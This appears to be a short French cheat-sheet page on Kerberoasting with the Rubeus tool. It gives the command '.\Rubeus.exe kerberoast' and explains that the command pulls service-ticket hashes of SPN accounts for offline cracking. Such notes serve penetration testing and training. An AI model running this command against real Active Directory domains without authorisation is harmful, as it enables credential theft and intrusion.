---
icon: ticket
---

# Kerberoasting avec Rubeus

### Lancer Kerberoast

Depuis une session utilisateur, par exemple `user1`, on lance :

{% code overflow="wrap" %}
```bash
.\Rubeus.exe kerberoast
```
{% endcode %}

Rubeus demande des tickets TGS pour les comptes avec SPN et retourne des hashes exploitables hors ligne.

<figure><img src="../../.gitbook/assets/{655421C0-BD2F-40A7-A1CC-E95C5E25F2B4}.png" alt=""><figcaption></figcaption></figure>
